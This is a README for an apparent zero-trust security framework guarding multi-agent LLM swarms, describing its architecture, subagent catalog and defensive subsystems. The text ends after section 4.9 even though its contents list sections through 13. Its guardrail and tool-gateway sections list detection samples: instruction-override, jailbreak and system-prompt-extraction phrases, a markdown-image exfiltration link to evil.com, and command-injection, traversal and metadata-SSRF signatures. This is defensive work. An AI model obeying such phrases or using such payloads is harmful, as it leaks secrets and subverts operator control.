# Walmerklx — Cryptographic Security Framework for AI Agents

[![Zero-Trust Security Mesh](https://img.shields.io/badge/Security-Zero--Trust%20DIFC%20Mesh-blue.svg)](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh)
[![Swarm Architecture](https://img.shields.io/badge/Swarm%20Ecosystem-8%20Swarms%20%7C%2080%20Subagents-green.svg)](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground)
[![Real Data Integration](https://img.shields.io/badge/Data%20Integration-Gemini%20%26%20Groq%20Live-brightgreen.svg)](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground/agents/common/walmerklx_wrapper.py)
[![Verification Status](https://img.shields.io/badge/Verification-92%2F92%20Automated%20Tests%20Passing-success.svg)](file:///o:/PROJECTS/Walmerklx/walmerklx_system/scripts/verify_system.py)
[![OWASP Coverage](https://img.shields.io/badge/OWASP%20Agentic%20AI-ASI01--ASI10%20Covered-blueviolet.svg)](file:///o:/PROJECTS/Walmerklx/walmerklx_system/attacks/attack_definitions.py)
[![License](https://img.shields.io/badge/License-Apache%202.0-orange.svg)](file:///o:/PROJECTS/Walmerklx/walmerklx_system/LICENSE)

> **Date & Time of Last Update:** October 28, 2026, 10:45:00 IST (2026-10-28T10:45:00+05:30)

Walmerklx is a defense-in-depth, zero-trust cryptographic security framework and orchestrator engineered specifically for autonomous Multi-Agent Systems (MAS). It bridges cryptographic policy enforcement, fine-grained information flow control, and decentralized runtime governance with an advanced **Google Agent Development Kit (ADK)** application plane coordinating **8 mission-critical production swarms comprising 80 specialized subagents** (10 subagents per swarm), coupled to a hardened desktop control panel (`SOFTWARES/WalmerklxClient`).

Autonomous agents execute against **genuine runtime data and multi-provider live LLM inference** ([Google Gemini 3.5 Flash Lite](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground/agents/common/walmerklx_wrapper.py) and [Groq GPT-OSS 20B/120B](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground/agents/common/walmerklx_wrapper.py)), real static codebase analysis, dependency audits, and telemetry, with transparent audit persistence in SQLite databases ([`walmerklx_decisions.db`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/walmerklx_decisions.db) and [`walmerklx_audit.db`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/walmerklx_audit.db)).

---

## Table of Contents

1. [Executive Summary & Problem Statement](#1-executive-summary--problem-statement)
2. [End-to-End System Architecture](#2-end-to-end-system-architecture)
3. [The 8 Multi-Agent Swarms & 80 Subagents Catalog](#3-the-8-multi-agent-swarms--80-subagents-catalog)
4. [Zero-Trust Security Mesh Subsystems](#4-zero-trust-security-mesh-subsystems)
   - [Workload Cryptography & Non-Human PKI (92 Identities)](#41-workload-cryptography--non-human-pki-92-identities)
   - [Multi-Dimensional Token-Bucket Rate Limiter & Cost Budgeting](#42-multi-dimensional-token-bucket-rate-limiter--cost-budgeting)
   - [Adaptive Circuit Breaker & Graph Loop / Ping-Pong Detector](#43-adaptive-circuit-breaker--graph-loop--ping-pong-detector)
   - [MCP Tool Security Gateway & DIFC Lattice](#44-mcp-tool-security-gateway--difc-lattice)
   - [Data Loss Prevention (DLP) & Secret Scrubber](#45-data-loss-prevention-dlp--secret-scrubber)
   - [Zero-Day Prompt Injection & Jailbreak Guardrails](#46-zero-day-prompt-injection--jailbreak-guardrails)
   - [SIEM Telemetry, Semantic Drift & Dynamic Bayesian Trust Engine](#47-siem-telemetry-semantic-drift--dynamic-bayesian-trust-engine)
   - [SOAR Automated Self-Healing Response Ladder](#48-soar-automated-self-healing-response-ladder)
   - [WebAssembly Isolated Sandbox (Wasmtime)](#49-webassembly-isolated-sandbox-wasmtime)
   - [Cryptographic Causal Audit DAG & Merkle Verifier](#410-cryptographic-causal-audit-dag--merkle-verifier)
5. [Empirical Security Benchmark (30-Attack Suite)](#5-empirical-security-benchmark-30-attack-suite)
6. [Technology Stack & Runtime Dependencies](#6-technology-stack--runtime-dependencies)
7. [Repository Structure & Codebase Map](#7-repository-structure--codebase-map)
8. [Getting Started & Operational Runbook](#8-getting-started--operational-runbook)
9. [Current Implementation Status & Verification Matrix](#9-current-implementation-status--verification-matrix)
10. [Technical Constraint Rectification & Production Audit](#10-technical-constraint-rectification--production-audit)
11. [The Need of This Software: Architectural Analysis of WalmerklxClient](#11-the-need-of-this-software-architectural-analysis-of-walmerklxclient)
12. [Security & Credential Hygiene](#12-security--credential-hygiene)
13. [License](#13-license)

---

## 1. Executive Summary & Problem Statement

### The Problem in Autonomous Multi-Agent Systems (MAS)

Traditional microservice security architectures (Envoy, Istio, API gateways) assume deterministic, human-governed services communicating over static REST/gRPC routes. In modern multi-agent systems, non-human LLM agents introduce critical attack surfaces:

1. **Ambient Authority & Identity Spoofing**: LLM subagents frequently run with shared, broad API keys, allowing compromised nodes to act with unrestricted permissions.
2. **Cascading Failure Meltdowns & Ping-Pong Loops**: Subagents negotiating tasks can fall into infinite recursive execution storms, exhausting API quotas and compute budgets in minutes.
3. **Indirect Prompt Injection & Goal Hijacking**: Malicious input embedded in external documents, emails, or databases can re-direct agent goals (OWASP ASI01/ASI04).
4. **Tool Misuse & Actuator Exploitation**: Unsanitized parameters fed to tool actuators can trigger command injection, directory traversal, SSRF, or data deletion (OWASP ASI02).
5. **Egress Secret & PII Leakage**: Generated completion tokens can inadvertently exfiltrate API keys, private keys, or protected health/financial PII (OWASP ASI07).
6. **Lack of Tamper-Evident Causal Provenance**: Typical logging systems cannot mathematically prove message ancestry or detect post-facto database log alteration.

### The Walmerklx Solution

Walmerklx implements a sidecar security mesh coupled to a Google ADK application layer. Every inter-agent message, tool execution, and LLM query passes through a multi-stage validation lattice enforcing **Zero Ambient Authority**, cryptographic workload identity, dynamic capability delegation, semantic guardrails, and immutable causal DAG auditing.

---

## 2. End-to-End System Architecture

```
+-------------------------------------------------------------------------------------------------------+
|                    DESKTOP CONTROL PANEL & PRESENTATION LAYER (SOFTWARES/WalmerklxClient)             |
|                 (Electron + React 19 + TypeScript + Vite | Context-Isolated Typed IPC Bridge)         |
|  - 14 Interactive Views (13 Feature Screens + Setup Wizard)  - Dual Light & Dark Liquid Glass Engine  |
|  - Real-Time Topology Canvas  - Dynamic Schema Configs  - DAG Flight Recorder  - 11/11 Passing Tests   |
+-------------------------------------------------------------------------------------------------------+
                                  │ (Port 8002 REST/WS & Port 8000 ADK REST)
                                  v
                                  +-------------------------------------------------------------+
                                  |                 Incoming Workload Ingress                   |
                                  |   (REST API, WebSockets, MCP JSON-RPC 2.0, OpenAI Proxy)   |
                                  +-------------------------------------------------------------+
                                                                 |
                                                                 v
+=======================================================================================================================================+
|                                                   Walmerklx ZERO-TRUST SECURITY MESH                                                  |
|                                                      (FastAPI Sidecar : Port 8002)                                                    |
|                                                                                                                                       |
|  [Stage 0: Zero Ambient Authority]      [Stage 1: AI Gateway Controls]               [Stage 2: MCP Tool Firewall]                     |
|  - Shadow Agent Discovery Engine        - Multi-Dimensional Token Bucket             - Deep JSON-RPC 2.0 Inspection                   |
|  - 92 Workload PKI Identities (X.509)   - RPM & TPM Rate Limiting                    - Parameter Injection Scanner (SSRF/SQLi/OS)    |
|  - Fast Revocation Bloom Filter (O(1))  - Adaptive Loop Circuit Breaker              - DIFC Tool Clearance Lattice (Biba/BLP)         |
|                                                                                                                                       |
|  [Stage 3: AIRS & Runtime Guardrails]   [Stage 4: Zero-Trust Lattice & SOAR]         [Stage 5: Cryptographic Audit Ledger]            |
|  - DLP & Secret Scrubber (Luhn/SSN/API) - Attenuated Capabilities (RSA-PSS)          - SHA3-256 Causal DAG Logger                     |
|  - Prompt Guardrail (DAN, Exfil, HTML)  - Dynamic Bayesian Trust Engine (Beta Dist)  - Merkle Inclusion Proofs                        |
|  - Semantic Drift & Cosine Baselines    - SOAR Quarantine Ladder                     - Real-Time Flight Recorder & SIEM Export        |
|  - Isolated Wasmtime Sandbox (Epoch)    - OPA Rego Policy Engine (opa.exe)           - WebSocket & Prometheus Telemetry Hub           |
+=======================================================================================================================================+
                                                                 |
                                                                 v
+=======================================================================================================================================+
|                                                 MULTI-PROVIDER REAL-DATA LLM GATEWAY                                                  |
|                                          (agents/common/walmerklx_wrapper.py : Failover Engine)                                       |
|                                                                                                                                       |
|       +---------------------------------------------+               +---------------------------------------------+                   |
|       |         Google Gemini Live Provider         |               |              Groq Live Provider             |                   |
|       |        Model: gemini-3.5-flash-lite         | <-----------> |         Model: openai/gpt-oss-20b          |                   |
|       |      Native JSON Extraction & Cleansing     |   Failover    |         OpenAI-Compatible JSON Object       |                   |
|       +---------------------------------------------+               +---------------------------------------------+                   |
|                                                              |                                                                        |
|                                Provenance, Data Freshness & Latency Telemetry Injection                                              |
|                                Persistent Auditing in SQLite: walmerklx_decisions.db                                                  |
+=======================================================================================================================================+
                                                                 |
                                                                 v
+=======================================================================================================================================+
|                                              8 PRODUCTION AGENT SWARMS (80 SUBAGENTS)                                                 |
|                                       (Google ADK Architecture : playground_server.py : Port 8000)                                    |
|                                                                                                                                       |
|  1. Trifecta Swarm (10)   : Parser, Presidio Shield, Prerequisite, Cognitive Load, Quiz, Socratic Coach, Weakness, Spaced Repetition,  |
|                             Study Plan Synthesizer, Certified Tutor Sign-Off HITL Gate                                                |
|  2. Finance Swarm (10)    : Ledger Audit, AML Fraud, Solvency Ratio, MPT Optimizer, Macro Sentiment, 95% Daily VaR, Tax-Alpha,        |
|                             Liquidity Shock, SEC/FINRA Compliance, Wealth Advisory Sign-Off HITL Gate                                 |
|  3. Medical Swarm (10)    : ESI Triage, EHR History, Differential Diagnosis, Biomarkers, Radiology, CYP450 Pharmacology,             |
|                             Allergy Safety Gate, Clinical Guidelines, Multidisciplinary Plan, Chief Attending Physician HITL Gate     |
|  4. Cyber Defense (10)    : SIEM Ingest, MITRE Intel, Behavioral Anomaly, Token Replay, Blast Radius Tracer, OPA Policy Evaluator,     |
|                             CVSS Contextualizer, Merkle Forensics Collector, SOAR Mitigation, SecOps Lead CISO HITL Gate              |
|  5. DevSecOps Swarm (10)  : SAST Scanner, SBOM Dependency Auditor, Entropy Secret Leak, License Compliance, IaC K8s Posture,         |
|                             OCI Container Layer, SLSA L3 Provenance, DAST API Fuzzer, Deployment Matrix, Lead SRE Release HITL Gate   |
|  6. Legal Swarm (10)      : Clause Extractor, Liability Analyzer, Super-Cap Evaluator, GDPR/AI Act Auditor, IP Rights Auditor,        |
|                             SLA Termination, Corporate Precedent, Jurisdiction Enforceability, Memorandum, General Counsel HITL Gate   |
|  7. E-Commerce Swarm (10) : Demand Forecaster, EOQ Optimizer, Maritime Supplier Risk, 3PL Warehouse Capacity, Freight Rate Optimizer,|
|                             Dynamic Margin Pricer, Omnichannel Allocation, ESG Carbon Auditor, PO Synthesizer, VP Operations HITL Gate|
|  8. Smart City Swarm (10) : Substation Grid Balancer, Traffic Congestion Dissipator, AQI Sensor Monitor, Flood Defense Auditor,      |
|                             Public Transit Coordinator, Dispatch Prioritizer, First Responder Green-Wave Router, Structural Sensors,  |
|                             Metropolitan Synthesizer, City Commissioner Authorization HITL Gate                                       |
+=======================================================================================================================================+
```

### Execution & Interception Flow

1. **Ingress**: An agent invocation or user prompt arrives at the system via REST (`/run`, `/api/run`), WebSocket, or MCP JSON-RPC.
2. **Identification & Discovery**: The sidecar identifies the source agent DID. [`ShadowAgentDiscovery`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/shadow_discovery.py) verifies the DID against `certs/registry.json`. Unknown or unverified DIDs are blocked with 0 ambient authority.
3. **Gateway Quotas**: [`TokenBucketLimiter`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/token_limiter.py) validates RPM, TPM, and hourly spend budgets. Surges exceeding 300% are flagged as runaway execution attacks.
4. **Graph Loop Checks**: [`AgentCircuitBreaker`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/circuit_breaker.py) inspects the call chain for cyclic graph loops and ping-pong execution storms between peer agents.
5. **Prompt Guardrail**: [`PromptGuardrail`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/security/guardrails.py) checks the payload for jailbreaks, instruction overrides, hidden HTML directives, and exfiltration patterns.
6. **DIFC Capability & OPA Evaluation**: The requested resource and action are evaluated against signed capabilities and OPA Rego policies (`policies/authorization.rego`).
7. **Execution**:
   - For sandboxed tools: Run inside [`WasmSandbox`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/wasm_sandbox/runner.py) with 10MB memory ceiling and epoch-interruption timeout.
   - For LLM inference: Dispatched via [`walmerklx_wrapper.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground/agents/common/walmerklx_wrapper.py) to Google Gemini or Groq, with transparent failover.
8. **Egress DLP Scrubber**: [`DLPScanner`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/security/dlp.py) scans response tokens for high-entropy secrets and regulated PII (using Luhn validation for credit cards), performing inline redaction.
9. **Causal Audit DAG**: [`DAGLogger`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/audit/dag_logger.py) commits the transaction into SQLite with hash $H(v) = \text{SHA3-256}(\text{canonical\_data}(v) \parallel \text{XOR}(\text{parent\_hashes}))$.
10. **Trust Update**: Bayesian trust engine updates the workload's $\alpha$ and $\beta$ parameters in `walmerklx_decisions.db`.

---

## 3. The 8 Multi-Agent Swarms & 80 Subagents Catalog

Walmerklx provides eight domain-specific swarms implemented using Google ADK workflow graphs. Each swarm features exactly 10 specialized subagents and incorporates a mandatory **Human-in-the-Loop (HITL)** approval gate before finalizing irreversible real-world decisions.

| Swarm Identifier | Swarm Name | Subagent ID | Subagent Name | Role & Responsibility |
|:---|:---|:---|:---|:---|
| **`trifecta_agent`** | **Adaptive Learning Swarm** | `parse_input` | Input Parser Agent | Extracts curriculum topic, tier, and user intent |
| | | `security_checkpoint` | Security & Presidio Guardrail | Anonymizes PII (SSN, email, phone) & checks prompt injections |
| | | `prerequisite_evaluator` | Prerequisite Knowledge Diagnostic | Evaluates foundational readiness and prerequisite concepts |
| | | `cognitive_load_balancer` | Cognitive Load Balancer | Calibrates working memory strain, instructional pacing, and chunking |
| | | `quiz_agent` | Interactive Quiz Evaluator | Generates adaptive questions and grades student responses |
| | | `pedagogical_coach` | Socratic Pedagogical Coach | Provides constructive conceptual feedback and remediation tips |
| | | `weakness_tracker` | Weakness Analytics Agent | Calculates subtopic mastery scores and generates priority vectors |
| | | `spaced_repetition_planner`| Spaced Repetition Scheduler | Computes Ebbinghaus decay intervals and recall milestones |
| | | `study_plan_generator` | Curriculum Planner & Synthesizer | Generates personalized 7-day curriculum and milestone benchmarks |
| | | `study_plan_approval` | **Certified Tutor Sign-Off (HITL)** | **Mandatory human educator sign-off before plan delivery** |
| **`finance_agent`** | **Quantitative Wealth Swarm** | `transaction_analyzer` | Ledger & Transaction Auditor | Parses asset allocations, cash flow statements, and trade ledgers |
| | | `fraud_detector` | AML & Anomaly Detector | Evaluates offshore transaction velocity, suspicious transfers, and AML risks |
| | | `credit_evaluator` | Solvency & Leverage Assessor | Evaluates solvency ratio, debt coverage, and margin credit limits |
| | | `portfolio_optimizer` | MPT & Sharpe Optimizer | Maximizes Sharpe ratio and calculates asset rebalancing weights |
| | | `market_sentiment` | Macro Sentiment Forecaster | Assesses macroeconomic trends, sector outlooks, and VIX volatility |
| | | `risk_assessment` | VaR & Stress-Testing Agent | Calculates 95% Daily Value-at-Risk and historical crisis drawdowns |
| | | `tax_loss_harvester` | Tax-Alpha & Loss Harvester | Identifies tax-lot loss harvesting and wash-sale replacements |
| | | `liquidity_stress_tester`| Liquidity Runway Tester | Simulates liquidity freezes and collateral haircut resilience |
| | | `regulatory_compliance` | SEC/FINRA Compliance Auditor | Verifies Reg BI fiduciary duty, KYC guidelines, and suitability rules |
| | | `wealth_advisory` | **Wealth Advisor Sign-Off (HITL)** | **Mandatory fiduciary advisor authorization before trade execution** |
| **`medical_agent`** | **Emergency Clinical Swarm** | `symptom_triage` | Emergency Acuity Triage | Scores Emergency Severity Index (ESI 1-5) and red-flag symptoms |
| | | `history_extractor` | EHR Medical History Extractor | Extracts past conditions, metabolic risks, and family hereditary history |
| | | `differential_diagnosis`| Differential Diagnosis Engine | Computes ranked differential diagnoses with ICD-10 codes |
| | | `biomarker_lab` | Biomarker & Lab Analyst | Audits cardiac enzymes (Troponin), renal function, and metabolic panels |
| | | `imaging_analysis` | Radiology & Scan Interpreter | Analyzes imaging findings for structural cardiopulmonary anomalies |
| | | `drug_interaction` | Pharmacology & CYP450 Engine | Cross-references contraindications and CYP enzyme metabolism conflicts |
| | | `allergy_safety` | Hypersensitivity Safety Gate | Screens beta-lactam, sulfa, and drug allergens for patient safety |
| | | `clinical_guidelines` | Evidence-Based Guideline Matcher| Matches clinical presentation with AHA/ACC and NICE pathways |
| | | `treatment_planner` | Multidisciplinary Care Planner | Constructs pharmacotherapy dosages, telemetry, and monitoring orders |
| | | `chief_physician_synthesis`| **Chief Physician Sign-Off (HITL)**| **Mandatory attending physician authorization before treatment** |
| **`cyber_defense_agent`**| **SecOps Incident Swarm** | `telemetry_ingest` | SIEM Telemetry Ingestion Agent | Normalizes network events, parses protocols, extracts indicators of compromise |
| | | `threat_correlator` | MITRE ATT&CK Correlator | Cross-references threat actor signatures, CVEs, and APT patterns |
| | | `anomaly_detector` | Behavioral Deviation Detector | Calculates statistical anomaly standard deviations and kill-chain phase |
| | | `credential_auditor` | Token Replay & mTLS Auditor | Audits bearer tokens, replay nonce signatures, and client cert bindings |
| | | `blast_radius_tracer` | Service Mesh Blast Tracer | Traces downstream mesh reachability and critical data asset exposure |
| | | `policy_evaluator` | Zero-Trust OPA Mesh Evaluator | Enforces cryptographic DID identity rules and evaluates Rego policies |
| | | `exploit_contextualizer` | CVSS 3.1 & Exploit Contextualizer| Assesses real-time CVSS scores and active in-the-wild weaponization |
| | | `forensic_collector` | Forensic Evidence Collector | Preserves tamper-evident Merkle hash chain-of-custody artifacts |
| | | `soar_responder` | SOAR Containment Planner | Formulates firewall packet drops, token revocation, and DID quarantines |
| | | `ciso_approval` | **SecOps Lead / CISO (HITL)** | **Mandatory human security officer approval before network isolation** |
| **`devsecops_agent`** | **CI/CD Supply Chain Swarm** | `sast_scanner` | SAST & Code Syntax Scanner | Performs static application code analysis and checks syntax rules |
| | | `sbom_vulnerability` | SBOM & CVE Dependency Auditor | Audits Software Bill of Materials (SBOM) and open-source vulnerabilities |
| | | `secret_leak_detector` | High-Entropy Secret Detector | Scans repository and environment configs for hardcoded credentials |
| | | `license_compliance_checker`| Open-Source License Auditor | Validates third-party licenses against commercial use standards |
| | | `iac_compliance` | IaC & Kubernetes Posture Checker| Validates Terraform and K8s manifests against CIS benchmark rules |
| | | `container_layer_auditor`| OCI Container Layer Auditor | Inspects container image layers, UID permissions, and base image provenance |
| | | `provenance_verifier` | SLSA Provenance Verifier | Verifies cryptographic builder attestations and Cosign image signatures |
| | | `dast_api_fuzzer` | DAST Dynamic API Fuzzer | Executes dynamic HTTP/REST fuzzing and exception resilience tests |
| | | `release_synthesizer` | Deployment Matrix Synthesizer | Constructs release risk scores and automated rollback directives |
| | | `sre_approval` | **Lead SRE Release Gate (HITL)** | **Mandatory human SRE approval before promoting container to production** |
| **`legal_agent`** | **Regulatory Compliance Swarm**| `clause_extractor` | Contract Clause Extractor | Parses agreement covenants, data rights, indemnities, and governing law |
| | | `risk_analyzer` | Liability & Exposure Analyzer | Calculates uncapped liability risks and spots unfavorable unilateral terms |
| | | `liability_cap_evaluator`| Liability Cap & Super-Cap Auditor| Audits aggregate liability limits, gross negligence carveouts, and super-caps |
| | | `privacy_auditor` | GDPR, CCPA & AI Act Auditor | Audits cross-border telemetry against EU AI Act & GDPR Article 28 |
| | | `ip_ownership_auditor` | IP Ownership & Model Rights | Verifies ownership of AI-generated assets and model training licenses |
| | | `sla_termination_checker`| SLA & Termination Checker | Audits uptime commitments, cure periods, and convenience exit clauses |
| | | `precedent_matcher` | Corporate Precedent Matcher | Compares clauses to organizational legal playbook and past negotiated contracts |
| | | `jurisdiction_enforceability`| Jurisdiction Evaluator | Assesses governing law, arbitration venues, and cross-border enforceability |
| | | `advisory_synthesizer` | Legal Memorandum Synthesizer | Formulates formal legal opinion and negotiation counter-proposals |
| | | `general_counsel_approval`| **General Counsel Sign-Off (HITL)**| **Mandatory legal counsel approval before signing or transmission** |
| **`ecommerce_agent`** | **Supply Chain & Logistics Swarm**| `demand_forecaster` | Seasonal Demand Forecaster | Forecasts SKU consumer velocity, seasonal surge spikes, and growth trends |
| | | `inventory_optimizer` | EOQ Inventory Optimizer | Computes optimal reorder volume, safety stock cushions, and carrying costs |
| | | `supplier_risk_auditor` | Maritime & Supplier Risk Auditor| Evaluates transshipment chokepoints, port delays, and tariff volatility |
| | | `warehouse_capacity_planner`| 3PL Warehouse Capacity Planner | Assesses fulfillment center utilization, pallet bays, and throughput |
| | | `freight_rate_optimizer`| Multimodal Freight Optimizer | Optimizes freight carrier costs across ocean, air express, and rail |
| | | `dynamic_pricer` | Price Elasticity & Margin Engine| Optimizes gross margins against competitor pricing and elasticity |
| | | `channel_allocation_balancer`| Omnichannel Inventory Balancer | Splits replenishment inventory across DTC, marketplace, and wholesale |
| | | `esg_carbon_auditor` | ESG & Scope 3 Carbon Auditor | Audits logistics transport carbon emissions and eco-packaging standards |
| | | `order_synthesizer` | Procurement PO Synthesizer | Compiles multi-supplier purchase orders and projected gross profit models |
| | | `vp_operations_approval`| **VP Operations Capital (HITL)** | **Mandatory executive approval before committing capital purchase orders** |
| **`smart_city_agent`** | **Grid & Transit Swarm** | `grid_balancer` | Electrical Grid Balancer | Monitors electrical grid frequency, substation strain, and battery reserves |
| | | `traffic_optimizer` | Traffic Congestion Dissipator | Adjusts arterial signal timings and analyzes real-time radar density |
| | | `environmental_monitor` | AQI & Environmental Sensor | Tracks localized particulate matter, flood gauge sensors, and toxic plumes |
| | | `water_drainage_auditor` | Stormwater & Flood Auditor | Monitors retention reservoirs, pump stations, and drainage capacity |
| | | `public_transit_coordinator`| Public Transit Coordinator | Coordinates bus rapid transit and light rail headway synchronization |
| | | `public_safety_dispatch` | Public Safety Dispatcher | Prioritizes 911 dispatch response, patrol positioning, and crowd safety |
| | | `emergency_router` | Green-Wave Emergency Router | Preempts traffic lights along optimal route for arriving emergency vehicles |
| | | `structural_sensor_monitor`| Structural Infrastructure Sensor | Monitors bridge strain deflection, tunnel ventilation, and road vibrations |
| | | `municipal_synthesizer` | Metropolitan Operations Synthesizer| Constructs coordinated utility load shifts and public warning broadcasts |
| | | `commissioner_approval` | **City Commissioner (HITL)** | **Mandatory commissioner sign-off before arterial light preemption** |

---

## 4. Zero-Trust Security Mesh Subsystems

### 4.1 Workload Cryptography & Non-Human PKI (92 Identities)
- **Root Certificate Authority**: Custom 4096-bit RSA Root CA (`certs/ca_cert.pem`, `certs/ca_key.pem`).
- **92 Registered Identities**: Encompasses all 8 Swarms + 1 alias (`Trifecta_Agent`) + 80 Subagents + 3 Infrastructure/Sidecar Nodes (`TestAgent`, `Walmerklx_Interceptor`, `Walmerklx_Sidecar_1`).
- **Directory Structure**: Every workload directory in `certs/` contains `agent_cert.pem`, `agent_key.pem`, and `did.txt`.
- **SPIFFE / SPIRE Integration**: [`SpiffeCertManager`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/spiffe_cert_manager.py) connects to a local SPIRE agent Workload API unix socket (`unix:///tmp/agent.sock`) or TCP socket (`tcp://127.0.0.1:8081`). Fails closed if the daemon is unavailable, ensuring fallback to the local X.509 CA is deterministic.
- **Fast Revocation Bloom Filter**: Implemented in [`fast_revocation.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/fast_revocation.py) with bit-array and murmur-style hashing for sub-microsecond ($O(1)$) capability revocation checks.

### 4.2 Multi-Dimensional Token-Bucket Rate Limiter & Cost Budgeting
- Defined in [`token_limiter.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/token_limiter.py).
- Enforces four simultaneous dimensions per workload:
  1. **RPM**: Requests per minute (default 120 RPM).
  2. **TPM**: Tokens per minute (default 100,000 TPM across prompt + completion).
  3. **Hourly USD Budget**: Configurable hourly spend ceiling (default $25.00/hour).
  4. **Runaway Cost Surge Detection**: Flags and aborts sudden token spikes exceeding 300% of historical rolling averages (`RunawayCostError`), neutralizing model-DoS attacks.

### 4.3 Adaptive Circuit Breaker & Graph Loop / Ping-Pong Detector
- Defined in [`circuit_breaker.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/circuit_breaker.py).
- Operates a stateful finite state machine (`CLOSED` -> `OPEN` -> `HALF_OPEN` -> `CLOSED`):
  - **Loop Detection**: Reconstructs execution call paths (`trace_chain`); if a cyclic node dependency is detected (e.g., $A \rightarrow B \rightarrow C \rightarrow A$), the call is aborted immediately.
  - **Ping-Pong Loop Mitigation**: Tracks directional edge velocity between pairs of agents. If ping-pong oscillations exceed threshold (4 calls within 10 seconds), the circuit trips to `OPEN` for a 30-second cooldown.

### 4.4 MCP Tool Security Gateway & DIFC Lattice
- Defined in [`mcp_gateway.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/mcp_gateway.py).
- Intercepts Model Context Protocol (MCP) JSON-RPC 2.0 messages:
  - Validates `tools/call`, `tools/list`, `resources/read`, and `prompts/get`.
  - **Parameter Sanitization**: Scans tool arguments recursively against regex signatures for OS command injection (`|`, `;`, `$(...)`), directory traversal (`../`, `/etc/passwd`), cloud metadata SSRF (`169.254.169.254`), and SQL injection (`UNION SELECT`).
  - **DIFC Lattice**: Enforces Biba Integrity (`UNTRUSTED` < `LOW` < `MEDIUM` < `HIGH` < `SANCTIFIED`) and Bell-LaPadula Secrecy (`PUBLIC` < `INTERNAL` < `CONFIDENTIAL` < `RESTRICTED` < `TOP_SECRET`) against [`tool_registry.json`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/policies/tool_registry.json).

### 4.5 Data Loss Prevention (DLP) & Secret Scrubber
- Defined in [`dlp.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/security/dlp.py).
- Provides real-time regex, checksum, and Shannon entropy scanning:
  - **API Tokens**: OpenAI (`sk-proj-`, `sk-live-`), Anthropic (`sk-ant-`), AWS Access Keys (`AKIA...`), AWS Secret Keys, GitHub tokens (`ghp_`), Google API keys (`AIza...`), JWT tokens, PEM private keys.
  - **Regulated PII**: Credit card numbers with **Luhn algorithm checksum verification** (eliminates false-positive number sequences), US Social Security Numbers (validates non-zero area/group/serial segments), Medical Record Numbers (MRN/EHR), email addresses, and telephone numbers.
  - Supports non-destructive discovery (`SCAN`) and inline redaction (`REDACT`).

### 4.6 Zero-Day Prompt Injection & Jailbreak Guardrails
- Defined in [`guardrails.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/security/guardrails.py).
- Evaluates prompts against high-precision adversarial vectors:
  - `INSTRUCTION_OVERRIDE`: Catches "ignore all previous instructions", "disregard prior directives".
  - `DEVELOPER_JAILBREAK`: Traps "DAN mode", "unrestricted mode", "developer mode enabled".
  - `SYSTEM_PROMPT_EXTRACTION`: Neutralizes "reveal your system prompt", "repeat the words above".
  - `MARKDOWN_IMAGE_EXFILTRATION`: Identifies URL parameter leaks in image tags (`![](https://evil.com?key=...)`).
  - `HIDDEN_HTML_INJECTION`: Strips HTML comment injection directives (`<!-- system override -->`).

### 4.7 SIEM Telemetry, Semantic Drift & Dynamic Bayesian Trust Engine
- Defined in [`telemetry.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/siem/telemetry.py) and [`trust.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/siem/trust.py).
- **Semantic Drift**: Compares prompt and response embeddings against ground-truth baseline persona vectors registered in [`swarm_baselines.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/swarm_baselines.py). Cosine distance $> 0.35$ triggers anomaly alerts.
- **Bayesian Reputation Engine**: Models workload trustworthiness as a continuous Beta distribution $B(\alpha, \beta)$ with mean $\mu = \frac{\alpha}{\alpha + \beta}$. Positive compliant observations increment $\alpha$ (+1.0); policy violations or unverified actions aggressively penalize $\beta$ (+2.0 to +5.0). Trust scores are persisted in `walmerklx_decisions.db`.

### 4.8 SOAR Automated Self-Healing Response Ladder
- Defined in [`response.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/soar/response.py).
- Executes autonomous containment through five escalating tiers:
  1. `MONITOR`: Trust $\ge 0.85$, Low risk $\rightarrow$ Passthrough telemetry logging.
  2. `RESTRICT`: Trust $0.60 - 0.84$, Medium risk $\rightarrow$ Revoke high-integrity actuator capabilities.
  3. `ISOLATE`: Trust $0.40 - 0.59$, High risk $\rightarrow$ Sever peer-to-peer delegation routes.
  4. `QUARANTINE`: Trust $< 0.40$, Critical risk $\rightarrow$ Invalidate workload X.509 cert in Bloom filter, revoke tokens.
  5. `TERMINATE`: Zero tolerance / Active exploit $\rightarrow$ Abort process execution and dispatch CISO alert.

### 4.9 WebAssembly Isolated Sandbox (Wasmtime)
- Defined in [`runner.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/wasm_sandbox/runner.py).
- Compiles and runs third-party and agent tool code with zero host privileges:
  - **Memory Ceiling**: Strict 10MB memory limit (`set_limits(memory_size=10*1024*1024)`).
  - **Epoch Interruption**: Employs Wasmtime epoch timer thread; runaway execution or infinite loops are forcefully terminated within 50ms with zero host freeze or CPU starvation.
